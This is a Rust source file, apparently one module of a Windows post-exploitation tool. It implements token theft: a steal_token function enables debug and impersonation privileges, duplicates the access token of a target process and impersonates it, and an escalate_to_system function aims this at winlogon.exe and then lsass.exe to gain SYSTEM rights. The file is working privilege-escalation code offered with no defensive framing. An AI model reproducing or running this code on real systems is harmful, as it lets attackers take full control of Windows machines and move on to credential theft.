use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;

// Security constants (these ARE exported by windows-sys 0.52)
use windows_sys::Win32::Security::{
    TOKEN_ALL_ACCESS, TOKEN_DUPLICATE, TOKEN_QUERY,
};

// These FUNCTIONS are missing — declare manually
#[link(name = "advapi32")]
extern "system" {
    fn OpenProcessToken(
        ProcessHandle: HANDLE,
        DesiredAccess: u32,
        TokenHandle: *mut HANDLE,
    ) -> BOOL;

    fn DuplicateTokenEx(
        hExistingToken: HANDLE,
        dwDesiredAccess: u32,
        lpTokenAttributes: *const std::ffi::c_void,
        ImpersonationLevel: i32,
        TokenType: i32,
        phNewToken: *mut HANDLE,
    ) -> BOOL;

    fn ImpersonateLoggedOnUser(hToken: HANDLE) -> BOOL;

    fn RevertToSelf() -> BOOL;
}

// Impersonation level and token type constants
const SECURITY_IMPERSONATION: i32 = 2;
const TOKEN_TYPE_IMPERSONATION: i32 = 2;

pub fn steal_token(target_pid: u32) -> bool {
    unsafe {
        crate::utils::win32::enable_privilege("SeDebugPrivilege");
        crate::utils::win32::enable_privilege("SeImpersonatePrivilege");

        let process = OpenProcess(PROCESS_QUERY_INFORMATION, 0, target_pid);
        if process == 0 {
            return false;
        }

        let mut token: HANDLE = 0;
        if OpenProcessToken(process, TOKEN_DUPLICATE | TOKEN_QUERY, &mut token) == 0 {
            CloseHandle(process);
            return false;
        }

        let mut dup: HANDLE = 0;
        let ok = DuplicateTokenEx(
            token,
            TOKEN_ALL_ACCESS,
            std::ptr::null(),
            SECURITY_IMPERSONATION,
            TOKEN_TYPE_IMPERSONATION,
            &mut dup,
        );
        CloseHandle(token);
        CloseHandle(process);

        if ok == 0 || dup == 0 {
            return false;
        }
        let result = ImpersonateLoggedOnUser(dup) != 0;
        if !result {
            CloseHandle(dup);
        }
        result
    }
}

pub fn escalate_to_system() -> bool {
    if let Some(pid) = crate::utils::process::find_pid("winlogon.exe") {
        if steal_token(pid) {
            return true;
        }
    }
    if let Some(pid) = crate::utils::process::find_pid("lsass.exe") {
        if steal_token(pid) {
            return true;
        }
    }
    false
}

#[allow(dead_code)]
pub fn revert() -> bool {
    unsafe { RevertToSelf() != 0 }
}
